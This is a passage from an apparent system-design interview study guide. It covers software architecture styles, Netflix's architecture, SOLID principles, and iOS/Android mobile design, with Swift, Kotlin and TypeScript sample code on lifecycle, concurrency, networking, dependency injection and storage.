| What is Consumer Group in Kafka? | A group of consumers that collectively consume a Kafka topic. Partitions are distributed across group members — enables parallel processing and horizontal scaling. |
| What is message idempotency? | Processing the same message multiple times produces the same result. Essential because brokers may deliver messages more than once (at-least-once delivery). |

---

## 10. Common Architecture Implementations

### Overview

```mermaid
flowchart TD
    subgraph NTier["N-Tier Architecture"]
        NT1["Client"] --> NT2["Presentation Layer"]
        NT2 --> NT3["Business Logic Layer"]
        NT3 --> NT4["Data Access Layer"]
        NT4 --> NT5["Database"]
    end

    subgraph Mono["Monolithic Architecture"]
        M1["Client"] --> M2["Monolith\n(All layers bundled)"]
        M2 --> M3["Database"]
    end

    subgraph Micro["Microservice Architecture"]
        MS1["Client"] --> MS2["API Gateway\nAuth, Rate Limiting, Routing"]
        MS2 --> MS3["User Service"]
        MS2 --> MS4["Order Service"]
        MS2 --> MS5["Payment Service"]
    end

    subgraph EDA2["Event-Driven Architecture"]
        ED1["Producer"] --> ED2["Event Broker"]
        ED2 --> ED3["Consumer A"]
        ED2 --> ED4["Consumer B"]
    end
```

| Architecture | Coupling | Scalability | Complexity | Best For |
|---|---|---|---|---|
| N-Tier | Medium | Limited | Low | Traditional enterprise apps |
| Monolithic | High | Hard to scale parts | Low initially | Small teams, prototypes |
| Microservices | Low | Per-service scaling | High | Large teams, independent scaling |
| Event-Driven | Very Low | Excellent | Medium-High | Real-time, async workflows |

---

## 11. Netflix Architecture

### Overview

```mermaid
flowchart TD
    USERS["Users\nWeb, Mobile, TV, Smart Devices"] --> ELB["AWS Elastic Load Balancer\nDistributes traffic"]
    ELB --> AGW["API Gateway\nAuthentication, Authorization\nRate Limiting, Routing"]
    AGW --> APIS["Microservices\n(per domain)"]

    APIS --> DBS["Databases\nCassandra, MySQL, Redis Cache"]
    APIS --> STREAM["Stream Processing\nApache Spark Streaming\nReal-time analytics"]
    APIS --> SEARCH["Search\nElasticsearch"]
    APIS --> MQ["Async Events\nKafka"]

    subgraph CDN["Content Delivery"]
        CF["Netflix CDN\nOpenConnect\nISP-embedded servers"]
    end

    USERS --> CF

    classDef user fill:#22c55e,color:#fff
    classDef aws fill:#f59e0b,color:#fff
    classDef service fill:#8b5cf6,color:#fff
    classDef cdn fill:#1e40af,color:#fff
    class USERS user
    class ELB,AGW aws
    class APIS,DBS,STREAM,SEARCH,MQ service
    class CF cdn
```

### Key Netflix Architecture Patterns

| Pattern | Implementation |
|---|---|
| CDN | OpenConnect — Netflix-owned CDN with ISP-embedded appliances |
| Resilience | Hystrix/Resilience4j circuit breakers, Chaos Engineering (Chaos Monkey) |
| BFF | Separate API per client type (iOS, Android, Web, TV, Smart TV) |
| Caching | Redis for session and personalization data |
| A/B Testing | Artwork, UI layout, recommendation algorithms tested on user subsets |

### Interview Talking Points

| Question | Answer |
|---|---|
| How does Netflix handle 250M+ concurrent streams? | OpenConnect CDN embedded at ISPs worldwide, microservices scaled per service, Cassandra for distributed high-throughput data, Zuul API Gateway for routing. |
| What is Chaos Engineering (Chaos Monkey)? | Netflix-pioneered practice of intentionally injecting failures (killing servers, slowing networks) in production to verify the system's resilience and auto-recovery. |

---

## 12. Mobile Design Best Practices

| Practice | Why |
|---|---|
| Clear navigation patterns | Users should always know where they are and how to navigate |
| Dependency Injection | Testability, loose coupling between components |
| No logic in Views | Views are hard to unit test — keep them as passive as possible |
| Modular Architecture | Teams work independently, features deployable separately |
| Composition over Inheritance | More flexible, avoids deep inheritance chains |
| Minimize State Duplication | Single source of truth prevents synchronization bugs |
| Use Async/Await | Non-blocking UI thread — smooth 60fps animations |
| Unidirectional Data Flow | Predictable state changes (Redux, MVI pattern) |
| Use DTOs | Separate API data models from domain models |

---

## 13. Top 5 Mobile System Design Concepts

### 1. API Communication Protocols

| Protocol | Use Case | Characteristics |
|---|---|---|
| REST | Standard data exchange | Simple, stateless, widely supported |
| WebSockets | Real-time bidirectional | Persistent, low-latency |
| GraphQL | Flexible data fetching | Client specifies fields, prevents over/under-fetching |
| gRPC | High-performance microservices | Protocol Buffers, HTTP/2, strong typing |

### 2. Real-time Update Strategies

| Strategy | Direction | Efficiency | Use Case |
|---|---|---|---|
| HTTP Polling | Client → Server repeated | Poor | Legacy systems |
| Long Polling | Client holds request | Medium | Fallback |
| SSE | Server → Client stream | Good | Notifications, feeds |
| WebSockets | Bidirectional | Excellent | Chat, gaming |
| Push Notifications | Server → Device | Battery-efficient | Alerts when app closed |

### 3. Mobile Storage Solutions

| Type | iOS | Android | Use For |
|---|---|---|---|
| Key-Value | UserDefaults | SharedPreferences | Settings, preferences |
| Relational DB | Core Data, SQLite | Room, SQLite | Complex structured data |
| Secure Storage | Keychain | EncryptedSharedPreferences | Tokens, passwords |
| File Storage | FileManager | File API | Images, documents |

### 4. Pagination Strategies

| Strategy | Mechanism | Pros | Cons |
|---|---|---|---|
| Limit-Offset | `LIMIT 20 OFFSET 40` | Simple | Data drift, slow at high offsets |
| Page-Based | `page=3&size=20` | Intuitive | Same drift issue |
| Keyset | `WHERE id > last_id LIMIT 20` | Fast, stable | Can't jump to arbitrary page |
| Cursor-Based | `after=cursor_token LIMIT 20` | Most stable, scalable | Complex implementation |

### 5. Dependency Injection

```typescript
// Without DI — tightly coupled, hard to test
class UserViewModel {
  private service = new UserService(new NetworkClient()); // hardcoded deps
}

// With DI — loosely coupled, easily testable
class UserViewModel {
  constructor(private readonly service: UserService) {} // injected
}

// iOS (Swift) — constructor injection
class ProfileViewController: UIViewController {
  init(viewModel: ProfileViewModel) {
    self.viewModel = viewModel
    super.init(nibName: nil, bundle: nil)
  }
}

// Android (Kotlin) — Hilt DI
@HiltViewModel
class ProfileViewModel @Inject constructor(
  private val userRepository: UserRepository
) : ViewModel()
```

---

## 14. SOLID Principles in UI

### Architecture Diagram

```mermaid
flowchart TD
    subgraph SOLID["SOLID Principles"]
        S["S — Single Responsibility\nOne class, one reason to change"]
        O["O — Open/Closed\nOpen for extension, closed for modification"]
        L["L — Liskov Substitution\nSubtypes must substitute base types"]
        I["I — Interface Segregation\nMany specific interfaces > one general"]
        D["D — Dependency Inversion\nDepend on abstractions, not concretions"]
    end

    classDef principle fill:#8b5cf6,color:#fff
    class S,O,L,I,D principle
```

### Applied to React/TypeScript

```typescript
// S — Single Responsibility: separate data fetching from rendering
// Bad: one component fetches AND renders AND validates
// Good: separate hooks, separate display components

function useUserData(userId: string) { /* fetch only */ }
function UserCard({ user }: { user: User }) { /* render only */ }

// O — Open/Closed: extend via composition, not modification
interface CellRenderer { render(value: unknown): React.ReactNode; }

class TextCellRenderer implements CellRenderer { render = (v) => <span>{String(v)}</span>; }
class BadgeCellRenderer implements CellRenderer { render = (v) => <Badge>{String(v)}</Badge>; }
// Add new renderer without modifying existing Table component

// I — Interface Segregation: small focused interfaces
interface Readable { read(): Data; }
interface Writable { write(data: Data): void; }
// Components depend only on what they need — not a bloated interface

// D — Dependency Inversion: depend on abstractions
interface ProductRepository {
  findById(id: string): Promise<Product>;
}

class ProductService {
  constructor(private readonly repo: ProductRepository) {} // abstraction
}
// Testing: inject MockProductRepository
// Production: inject HttpProductRepository
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is the "Massive ViewController" problem? | In iOS MVC, the UIViewController ends up handling UI, networking, and data logic — violating SRP. Fixed by extracting to ViewModels (MVVM) or Presenters (MVP). |
| How does OCP apply to React components? | Design components to accept new behavior via props/composition rather than modifying existing code. Example: render prop, children, or strategy patterns. |
| How does DIP apply to data fetching? | Components depend on abstractions (repository interfaces) not concrete implementations (specific API clients). Enables swapping REST for GraphQL without touching components. |

---

## Cross-Cutting Themes

### Architecture Selection Guide

```mermaid
flowchart TD
    START(["Design Decision"]) --> Q1{"Real-time needed?"}
    Q1 -->|"Bidirectional"| WS2["WebSocket\nChat, Gaming, Collaboration"]
    Q1 -->|"Server-to-client only"| SSE2["SSE or Webhook\nNotifications, Feeds"]
    Q1 -->|"No"| Q2{"Offline needed?"}
    Q2 -->|"Yes"| PWA2["PWA + Service Worker\nWorkbox caching"]
    Q2 -->|"No"| Q3{"Multi-channel delivery?"}
    Q3 -->|"Web + Mobile + IoT"| HEAD["Headless Architecture\nAPI-first backend"]
    Q3 -->|"Web only"| Q4{"Team size?"}
    Q4 -->|"Large"| EDA3["Event-Driven + Microservices"]
    Q4 -->|"Small"| MON["Monolith or N-Tier"]

    classDef decision fill:#8b5cf6,color:#fff
    classDef solution fill:#22c55e,color:#fff
    classDef start fill:#0f172a,color:#fff
    class START start
    class Q1,Q2,Q3,Q4 decision
    class WS2,SSE2,PWA2,HEAD,EDA3,MON solution
```

### Common Red Flags to Avoid

| Red Flag | Why It's Wrong | Correct Answer |
|---|---|---|
| "We poll every second for updates" | Creates massive server load, wastes bandwidth. | Use WebSockets or SSE for real-time. Long polling as a last resort. |
| "Our monolith handles 10M users fine" | Eventually becomes deployment bottleneck — one team blocks all others. | Identify bounded contexts and extract microservices incrementally. |
| "We don't need DI — we new up dependencies" | Tight coupling — impossible to unit test, hard to swap implementations. | Use constructor injection throughout. DI containers for large apps. |
| "CQRS everywhere, even for simple CRUD" | Over-engineering — adds complexity without benefit for simple data models. | Use CQRS only when read/write scaling needs diverge significantly. |
| "Our Service Worker caches everything" | Caching API responses aggressively leads to stale data and broken UX. | Apply appropriate strategy per resource: cache-first for assets, network-first for API data. |

---

*UI Design Implementation Concepts — Complete Guide | Generated July 2026*


---

<a id="document-005"></a>
## Source: `consolidated_md\Description-UI-Framework-AAAAA-Complete.md`

> Source content follows verbatim. The archived source is the canonical copy.

# Mobile System Design — Complete Guide (iOS & Android)

---

## Table of Contents

1. [Mobile System Design Overview](#1-mobile-system-design-overview)
2. [UI Frameworks](#2-ui-frameworks)
3. [Application Lifecycle Management](#3-application-lifecycle-management)
4. [Threading & Concurrency](#4-threading--concurrency)
5. [Navigation](#5-navigation)
6. [Data Binding & Reactive Programming](#6-data-binding--reactive-programming)
7. [API Design & Networking](#7-api-design--networking)
8. [Software Architecture Patterns](#8-software-architecture-patterns)
9. [GOF Design Patterns in Mobile](#9-gof-design-patterns-in-mobile)
10. [Dependency Injection](#10-dependency-injection)
11. [Data Storage](#11-data-storage)
12. [Observability & Testing](#12-observability--testing)
13. [Privacy & Security](#13-privacy--security)
14. [Advanced Topics](#14-advanced-topics)
15. [Interview Strategy](#15-interview-strategy)

---

## 1. Mobile System Design Overview

### The RADIO Framework for Mobile Design Interviews

```mermaid
flowchart TD
    R["R — Requirements\nFunctional + Non-functional\nEdge cases, constraints"]
    A["A — Architecture\nHigh-level components\nData flows, services"]
    D["D — Data Model\nEntities, relationships\nStorage strategy"]
    I["I — Interfaces\nAPI design, contracts\nScreen flows"]
    O["O — Optimization\nPerformance, caching\nScalability, offline"]

    R --> A --> D --> I --> O

    classDef step fill:#8b5cf6,color:#fff
    class R,A,D,I,O step
```

### Non-Functional Requirements for Mobile

| Category | Requirements |
|---|---|
| Performance | < 100ms UI response, 60fps smooth scroll, < 3s cold start |
| Reliability | Offline support, graceful degradation, crash rate < 0.1% |
| Security | Biometric auth, secure storage, certificate pinning |
| Scalability | Pagination, lazy loading, data compression |
| Battery | Background processing minimized, wake locks avoided |
| Accessibility | VoiceOver/TalkBack support, dynamic font sizes |

---

## 2. UI Frameworks

### iOS vs Android Framework Comparison

```mermaid
flowchart LR
    subgraph iOS["iOS UI Frameworks"]
        SWIFTUI["SwiftUI\nDeclarative (2019+)\nCross-Apple-platform\nState-driven"]
        UIKIT["UIKit\nImperative (2008)\nMature, full control\nCustom transitions"]
    end

    subgraph Android["Android UI Frameworks"]
        COMPOSE["Jetpack Compose\nDeclarative (2021+)\nKotlin-first\nMaterial 3"]
        VSYS["View System (XML)\nImperative (2008)\nMature, broad support"]
    end

    SWIFTUI -.->|"Same paradigm"| COMPOSE
    UIKIT -.->|"Same paradigm"| VSYS

    classDef ios fill:#0078D4,color:#fff
    classDef android fill:#22c55e,color:#fff
    class SWIFTUI,UIKIT ios
    class COMPOSE,VSYS android
```

| Framework | Platform | Paradigm | Pros | Cons |
|---|---|---|---|---|
| SwiftUI | iOS 13+ | Declarative | Less boilerplate, preview canvas, cross-Apple-platform | Less mature, some UIKit features still missing |
| UIKit | iOS 2+ | Imperative | Full control, proven APIs, large community | Verbose, delegate patterns, boilerplate |
| Jetpack Compose | Android API 21+ | Declarative | Kotlin-first, composable functions, live preview | Newer, some View System features require interop |
| View System (XML) | All Android | Imperative | Broad support, familiar, extensive tooling | Verbose XML, findById pattern error-prone |

### SwiftUI vs UIKit Code Comparison

```swift
// SwiftUI — declarative, state-driven
struct UserProfileView: View {
    @StateObject private var viewModel = UserProfileViewModel()

    var body: some View {
        VStack {
            if viewModel.isLoading {
                ProgressView()
            } else {
                Text(viewModel.user?.name ?? "")
                    .font(.title)
            }
        }
        .task { await viewModel.loadUser() }
    }
}

// UIKit — imperative, delegate-based
class UserProfileViewController: UIViewController {
    private let nameLabel = UILabel()
    private let viewModel = UserProfileViewModel()

    override func viewDidLoad() {
        super.viewDidLoad()
        setupUI()
        bindViewModel()
        viewModel.loadUser()
    }

    private func bindViewModel() {
        viewModel.onUserLoaded = { [weak self] user in
            DispatchQueue.main.async {
                self?.nameLabel.text = user.name
            }
        }
    }
}
```

### Jetpack Compose vs XML

```kotlin
// Jetpack Compose — declarative
@Composable
fun UserProfileScreen(viewModel: UserProfileViewModel = hiltViewModel()) {
    val uiState by viewModel.uiState.collectAsState()

    when (uiState) {
        is UiState.Loading -> CircularProgressIndicator()
        is UiState.Success -> Text(
            text = uiState.user.name,
            style = MaterialTheme.typography.headlineMedium
        )
    }
}

// XML View System — imperative
class UserProfileFragment : Fragment(R.layout.fragment_user_profile) {
    private val viewModel: UserProfileViewModel by viewModels()

    override fun onViewCreated(view: View, savedInstanceState: Bundle?) {
        super.onViewCreated(view, savedInstanceState)
        viewModel.uiState.observe(viewLifecycleOwner) { state ->
            when (state) {
                is UiState.Loading -> binding.progressBar.isVisible = true
                is UiState.Success -> binding.nameText.text = state.user.name
            }
        }
    }
}
```

---

## 3. Application Lifecycle Management

### iOS App Lifecycle

```mermaid
stateDiagram-v2
    [*] --> NotRunning
    NotRunning --> InActive: Launch
    InActive --> Active: App appears
    Active --> InActive: Phone call/notification
    InActive --> Background: Home button
    Background --> Suspended: OS suspends
    Suspended --> Background: Resume
    Background --> NotRunning: OS terminates (low memory)

    note right of Background: viewDidDisappear\nsave state here
    note right of Active: viewDidAppear\nresume timers
```

### Android Activity Lifecycle

```mermaid
stateDiagram-v2
    [*] --> Created: onCreate()
    Created --> Started: onStart()
    Started --> Resumed: onResume()
    Resumed --> Paused: onPause()
    Paused --> Resumed: onResume()
    Paused --> Stopped: onStop()
    Stopped --> Resumed: onRestart() → onStart()
    Stopped --> Destroyed: onDestroy()
    Destroyed --> [*]

    note right of Paused: save transient state\nrelease camera/GPS
    note right of Stopped: save persistent state
```

### Interview Talking Points

| Question | Answer |
|---|---|
| When should you save state in iOS? | `viewWillDisappear` for UI state; `sceneWillResignActive` for app-level saves; `sceneWillEnterForeground` to refresh stale data. |
| What is `onSaveInstanceState` in Android? | Called before the Activity is destroyed (rotation, back-stack). Use it to save lightweight UI state (scroll position, input text). Restore in `onCreate` via the Bundle. Not for persistent data. |
| What happens to a Swift ViewController in the background? | iOS may terminate background apps to reclaim memory. Always save critical state before entering background; reload on resume. |
| Why use `weak self` in closures? | Prevents retain cycles — if a ViewController holds a closure, and the closure captures `self`, a strong reference cycle forms and memory leaks. `weak self` breaks the cycle. |

---

## 4. Threading & Concurrency

### Concurrency Models

```mermaid
flowchart TD
    subgraph iOS["iOS — Grand Central Dispatch (GCD) / Swift Concurrency"]
        MAIN_IOS["Main Thread\nUI updates only"]
        GCD["DispatchQueue\nBackground work\nglobal(qos:)"]
        ASYNC_IOS["async/await\nStructured concurrency\nSwift 5.5+"]
        ACTOR["Actors\nThread-safe state\nSwift 5.5+"]
    end

    subgraph Android["Android — Coroutines"]
        MAIN_AND["Main (UI) Dispatcher\nUI updates only"]
        IO["IO Dispatcher\nNetwork, DB\n(64 threads)"]
        DEFAULT["Default Dispatcher\nCPU-intensive\n(thread per CPU core)"]
        FLOW["StateFlow / SharedFlow\nReactive streams"]
    end

    classDef ios fill:#0078D4,color:#fff
    classDef android fill:#22c55e,color:#fff
    class MAIN_IOS,GCD,ASYNC_IOS,ACTOR ios
    class MAIN_AND,IO,DEFAULT,FLOW android
```

### Threading Code Examples

```swift
// iOS — Swift async/await (modern)
class UserRepository {
    func fetchUser(id: String) async throws -> User {
        let (data, _) = try await URLSession.shared.data(from: URL(string: "api/users/\(id)")!)
        return try JSONDecoder().decode(User.self, from: data)
    }
}

// iOS — Actor for thread-safe state
actor Cache {
    private var storage: [String: Any] = [:]

    func set(_ key: String, value: Any) {
        storage[key] = value
    }

    func get(_ key: String) -> Any? {
        storage[key]
    }
}

// iOS — GCD (legacy)
DispatchQueue.global(qos: .userInitiated).async {
    let data = fetchData() // heavy work off main thread
    DispatchQueue.main.async {
        self.updateUI(data) // UI updates on main thread
    }
}
```

```kotlin
// Android — Coroutines
class UserViewModel @Inject constructor(
    private val repository: UserRepository
) : ViewModel() {

    private val _uiState = MutableStateFlow<UiState>(UiState.Loading)
    val uiState: StateFlow<UiState> = _uiState.asStateFlow()

    fun loadUser(id: String) {
        viewModelScope.launch {
            _uiState.value = UiState.Loading
            runCatching {
                withContext(Dispatchers.IO) { repository.fetchUser(id) }
            }.onSuccess { user ->
                _uiState.value = UiState.Success(user)
            }.onFailure { error ->
                _uiState.value = UiState.Error(error.message)
            }
        }
    }
}
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is `Dispatchers.Main` in Android? | The main UI thread dispatcher. Used to update UI. All state updates to LiveData/StateFlow that trigger recomposition must happen here. |
| What is a Swift Actor? | A reference type that protects its mutable state from data races — only one task accesses it at a time. Replaces locks/serial queues with language-enforced safety. |
| What is a Coroutine vs a Thread? | A coroutine is a lightweight suspendable computation — thousands can run on a small thread pool. Threads are OS-level, expensive. Coroutines don't block threads when suspended. |
| What happens if you update UI from a background thread? | Crash or undefined behavior. iOS: `UIKit` is not thread-safe. Android: throws `CalledFromWrongThreadException`. Always dispatch UI updates to main thread. |

---

## 5. Navigation

### Navigation Patterns

| Pattern | iOS | Android |
|---|---|---|
| Push/Pop Stack | `UINavigationController`, SwiftUI `NavigationStack` | `FragmentManager` back stack, Compose `NavController` |
| Tab-Based | `UITabBarController`, SwiftUI `TabView` | `BottomNavigationView`, Compose `NavigationBar` |
| Modals | `present(vc, animated:)`, SwiftUI `.sheet` | `DialogFragment`, Compose `ModalBottomSheet` |
| Deep Linking | `UIApplicationDelegate openURL`, `onOpenURL` | Android Intent filters, Compose `NavDeepLink` |

```swift
// SwiftUI Navigation
struct AppView: View {
    var body: some View {
        NavigationStack {
            ContentView()
                .navigationDestination(for: User.self) { user in
                    UserDetailView(user: user)
                }
        }
    }
}
```

```kotlin
// Jetpack Compose Navigation
@Composable
fun AppNavigation(navController: NavHostController = rememberNavController()) {
    NavHost(navController = navController, startDestination = "home") {
        composable("home") { HomeScreen(navController) }
        composable("user/{userId}") { backStack ->
            val userId = backStack.arguments?.getString("userId")
            UserDetailScreen(userId = userId, navController = navController)
        }
    }
}
```

---

## 6. Data Binding & Reactive Programming

### Reactive Architecture Diagram

```mermaid
flowchart LR
    subgraph iOS["iOS — Combine"]
        MODEL_IOS["@Published property\nViewModel"] -->|"Publisher"| VIEW_IOS["View\n.onReceive / .sink"]
    end

    subgraph Android["Android — StateFlow / LiveData"]
        MODEL_AND["MutableStateFlow\nViewModel"] -->|"Flow stream"| VIEW_AND["Composable\n.collectAsState()"]
    end

    classDef ios fill:#0078D4,color:#fff
    classDef android fill:#22c55e,color:#fff
    class MODEL_IOS,VIEW_IOS ios
    class MODEL_AND,VIEW_AND android
```

| Framework | iOS | Android |
|---|---|---|
| Reactive Library | Combine (Apple), RxSwift (third-party) | Kotlin Flow, LiveData, RxJava |
| State Container | `@Published`, `@State`, `@ObservableObject` | `StateFlow`, `MutableState` (Compose) |
| Binding Primitive | `@Binding`, `$` two-way binding | `mutableStateOf`, `remember` |

```swift
// iOS Combine — ViewModel
class UserViewModel: ObservableObject {
    @Published var users: [User] = []
    @Published var isLoading = false
    private var cancellables = Set<AnyCancellable>()

    func loadUsers() {
        isLoading = true
        URLSession.shared.dataTaskPublisher(for: url)
            .map(\.data)
            .decode(type: [User].self, decoder: JSONDecoder())
            .receive(on: DispatchQueue.main)
            .sink(
                receiveCompletion: { [weak self] _ in self?.isLoading = false },
                receiveValue: { [weak self] in self?.users = $0 }
            )
            .store(in: &cancellables)
    }
}
```

---

## 7. API Design & Networking

### Networking Stack

```mermaid
flowchart TD
    APP["App Layer\nViewModel / Repository"] --> HTTP["HTTP Client"]

    subgraph iOS_Net["iOS"]
        URLSession["URLSession\n(built-in)"]
        Alamofire["Alamofire\n(third-party)"]
    end

    subgraph Android_Net["Android"]
        OkHttp["OkHttp\n(core client)"]
        Retrofit["Retrofit\n(type-safe wrapper)"]
    end

    HTTP --> AUTH["Auth Interceptor\nBearer token injection"]
    AUTH --> RETRY["Retry Policy\nExponential backoff"]
    RETRY --> NETWORK["Network Layer"]

    classDef ios fill:#0078D4,color:#fff
    classDef android fill:#22c55e,color:#fff
    class URLSession,Alamofire ios
    class OkHttp,Retrofit android
```

### Retrofit Example (Android)

```kotlin
// API interface
interface UserApi {
    @GET("users/{id}")
    suspend fun getUser(@Path("id") id: String): UserDto

    @POST("users")
    suspend fun createUser(@Body request: CreateUserRequest): UserDto
}

// OkHttp client with auth interceptor
val okHttpClient = OkHttpClient.Builder()
    .addInterceptor { chain ->
        val request = chain.request().newBuilder()
            .addHeader("Authorization", "Bearer ${tokenManager.getToken()}")
            .build()
        chain.proceed(request)
    }
    .addInterceptor(HttpLoggingInterceptor().apply { level = Level.BODY })
    .build()

val retrofit = Retrofit.Builder()
    .baseUrl(BuildConfig.API_BASE_URL)
    .client(okHttpClient)
    .addConverterFactory(GsonConverterFactory.create())
    .build()
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is certificate pinning? | Hardcodes the expected server TLS certificate/public key in the app. Prevents MITM attacks even if a certificate authority is compromised. Must be updated before cert expiry. |
| What is exponential backoff? | On network failure, retry with increasing delays: 1s, 2s, 4s, 8s + jitter. Prevents thundering herd when all clients retry simultaneously after server recovery. |
| What is a circuit breaker in mobile? | After N consecutive failures, stop sending requests for a cool-down period. Protects backend and saves battery — fail fast instead of waiting for timeouts. |

---

## 8. Software Architecture Patterns

### Pattern Evolution

```mermaid
flowchart TD
    MVC["MVC — Model View Controller\nController mediates\nMassive ViewController problem"] -->
    MVP["MVP — Model View Presenter\nPassive View\nPresenter handles logic\nTestable"] -->
    MVVM["MVVM — Model View ViewModel\nBindings update View\nNo View ref in ViewModel\nMost popular"] -->
    MVI["MVI — Model View Intent\nUnidirectional Data Flow\nSingle immutable state\nPredictable"]

    CLEAN["Clean Architecture\nDomain → Data → Presentation\nDependency Rule\nUse cases"] --> VIPER["VIPER (iOS)\nView Interactor Presenter Entity Router\nStrict separation\nLarge teams"]

    classDef pattern fill:#8b5cf6,color:#fff
    class MVC,MVP,MVVM,MVI,CLEAN,VIPER pattern
```

### MVVM Implementation

```typescript
// React MVVM equivalent
// Model (data entity)
interface User { id: string; name: string; email: string; }

// ViewModel (state + business logic)
function useUserViewModel(userId: string) {
  const [user, setUser] = React.useState<User | null>(null);
  const [isLoading, setIsLoading] = React.useState(false);
  const [error, setError] = React.useState<string | null>(null);

  const loadUser = React.useCallback(async () => {
    setIsLoading(true);
    setError(null);
    try {
      const data = await userRepository.findById(userId);
      setUser(data);
    } catch (e) {
      setError(e instanceof Error ? e.message : 'Unknown error');
    } finally {
      setIsLoading(false);
    }
  }, [userId]);

  React.useEffect(() => { loadUser(); }, [loadUser]);
  return { user, isLoading, error, reload: loadUser };
}

// View (pure rendering, no business logic)
function UserProfileView({ userId }: { userId: string }) {
  const { user, isLoading, error } = useUserViewModel(userId);
  if (isLoading) return <Spinner />;
  if (error) return <ErrorMessage message={error} />;
  return <div>{user?.name}</div>;
}
```

### Architecture Pattern Comparison

| Pattern | Testability | Boilerplate | Best For |
|---|---|---|---|
| MVC | Hard (Massive VC) | Low | Small apps, rapid prototypes |
| MVP | Good (Passive View) | Medium | Classic Android XML apps |
| MVVM | Excellent (ViewModel testable) | Medium | Modern iOS/Android, React |
| MVI | Excellent (pure functions) | High | Complex state, Redux-style apps |
| Clean + VIPER | Excellent | Very High | Large teams, domain-rich apps |

---

## 9. GOF Design Patterns in Mobile

### Creational Patterns

| Pattern | Intent | Mobile Example |
|---|---|---|
| Singleton | One instance app-wide | `UserDefaults.standard`, `NetworkManager.shared` |
| Factory Method | Subclass decides which object to create | `ViewControllerFactory.makeProfile()` |
| Abstract Factory | Family of related objects | `ThemeFactory` → LightTheme / DarkTheme |
| Builder | Complex object construction step by step | `URLRequest` builder, `AlertDialog.Builder` |
| Prototype | Clone an existing object | Copying a configuration object with overrides |

### Structural Patterns

| Pattern | Intent | Mobile Example |
|---|---|---|
| Adapter | Bridge incompatible interfaces | Wrapping a REST client to match a repository protocol |
| Decorator | Add behavior by wrapping | Logging decorator around a network client |
| Facade | Simplified interface to complex subsystem | `AuthManager` wrapping Keychain + token refresh + biometric |
| Composite | Treat single objects and compositions uniformly | UIView hierarchy — view tree is a Composite |
| Proxy | Surrogate for another object | Image placeholder while loading — proxy for the real image |

### Behavioral Patterns

| Pattern | Intent | Mobile Example |
|---|---|---|
| Observer | Notify dependents of state changes | NotificationCenter, LiveData, Combine, Flow |
| Strategy | Swap algorithms at runtime | Authentication strategy — OTP vs Biometric vs Password |
| Command | Encapsulate a request as an object | Undo/redo actions, queued network requests |
| Template Method | Skeleton algorithm; subclasses fill in steps | `BaseViewController` with `setupUI()` / `bindViewModel()` hooks |
| Chain of Responsibility | Pass request through handler chain | Middleware — auth → logging → rate limit → actual handler |

### Code: Observer Pattern (iOS Combine)

```swift
// Publisher-Subscriber via Combine
class StockPriceService: ObservableObject {
    @Published var currentPrice: Double = 0.0
    private var timer: AnyCancellable?

    func startStreaming(symbol: String) {
        timer = Timer.publish(every: 1.0, on: .main, in: .common)
            .autoconnect()
            .sink { [weak self] _ in
                self?.currentPrice = Double.random(in: 150...160) // simulated
            }
    }
}

struct StockView: View {
    @ObservedObject var service: StockPriceService
    var body: some View {
        Text("$\(service.currentPrice, specifier: "%.2f")")
    }
}
```

---

## 10. Dependency Injection

### DI Architecture

```mermaid
flowchart TD
    subgraph iOS_DI["iOS — Swinject / Manual DI"]
        CONTAINER_IOS["DI Container\nSwinject Container"]
        CONTAINER_IOS -->|"resolve()"| VC["ViewController"]
        CONTAINER_IOS -->|"resolve()"| VM_IOS["ViewModel"]
        VM_IOS -->|"injected"| REPO_IOS["Repository"]
        REPO_IOS -->|"injected"| NET_IOS["NetworkClient"]
    end

    subgraph Android_DI["Android — Hilt / Dagger"]
        HILT["@HiltAndroidApp\nComponent Graph"]
        HILT -->|"@Inject"| VM_AND["@HiltViewModel\nViewModel"]
        VM_AND -->|"@Inject"| REPO_AND["Repository"]
        REPO_AND -->|"@Inject"| NET_AND["Retrofit"]
    end

    classDef ios fill:#0078D4,color:#fff
    classDef android fill:#22c55e,color:#fff
    class CONTAINER_IOS,VC,VM_IOS,REPO_IOS,NET_IOS ios
    class HILT,VM_AND,REPO_AND,NET_AND android
```

```kotlin
// Android Hilt DI
@HiltAndroidApp
class MyApplication : Application()

@Module
@InstallIn(SingletonComponent::class)
object NetworkModule {
    @Provides
    @Singleton
    fun provideRetrofit(): UserApi = Retrofit.Builder()
        .baseUrl(BuildConfig.API_URL)
        .build()
        .create(UserApi::class.java)
}

@HiltViewModel
class UserViewModel @Inject constructor(
    private val repository: UserRepository
) : ViewModel()
```

---

## 11. Data Storage

### Storage Decision Matrix

```mermaid
flowchart TD
    Q1{"Data Type?"} -->|"Simple key-value settings"| KV["UserDefaults (iOS)\nSharedPreferences (Android)"]
    Q1 -->|"Structured relational data"| DB["Core Data / SQLite (iOS)\nRoom / SQLite (Android)"]
    Q1 -->|"Sensitive credentials"| SEC["Keychain (iOS)\nEncryptedSharedPrefs / KeyStore (Android)"]
    Q1 -->|"Files, images"| FILE["FileManager (iOS)\nFile API (Android)"]
    Q1 -->|"Offline-first complex sync"| SYNC["Realm / WatermelonDB\nCloud sync (CloudKit / Firebase)"]

    classDef decision fill:#8b5cf6,color:#fff
    classDef solution fill:#22c55e,color:#fff
    class Q1 decision
    class KV,DB,SEC,FILE,SYNC solution
```

| Storage Type | iOS | Android | Use For |
|---|---|---|---|
| Key-Value | `UserDefaults` | `SharedPreferences` | Settings, flags, small values |
| Relational | Core Data, SQLite | Room (ORM), SQLite | Complex queries, relationships |
| Secure | Keychain | `EncryptedSharedPreferences`, Keystore | Tokens, passwords, biometric keys |
| File | `FileManager` | `File`, `Context.filesDir` | Media, documents, cache |
| Cloud Sync | CloudKit, iCloud | Firebase, Sync Manager | Cross-device sync |

```kotlin
// Room Database (Android)
@Entity(tableName = "users")
data class UserEntity(
    @PrimaryKey val id: String,
    val name: String,
    val email: String
)

@Dao
interface UserDao {
    @Query("SELECT * FROM users WHERE id = :id")
    suspend fun findById(id: String): UserEntity?

    @Insert(onConflict = OnConflictStrategy.REPLACE)
    suspend fun upsert(user: UserEntity)
}

@Database(entities = [UserEntity::class], version = 1)
abstract class AppDatabase : RoomDatabase() {
    abstract fun userDao(): UserDao
}
```

---

## 12. Observability & Testing

### Testing Pyramid

```mermaid
flowchart TD
    E2E["E2E Tests (top)\nXCUITest (iOS)\nEspresso / Detox (Android)\nSlow, expensive, full stack"]
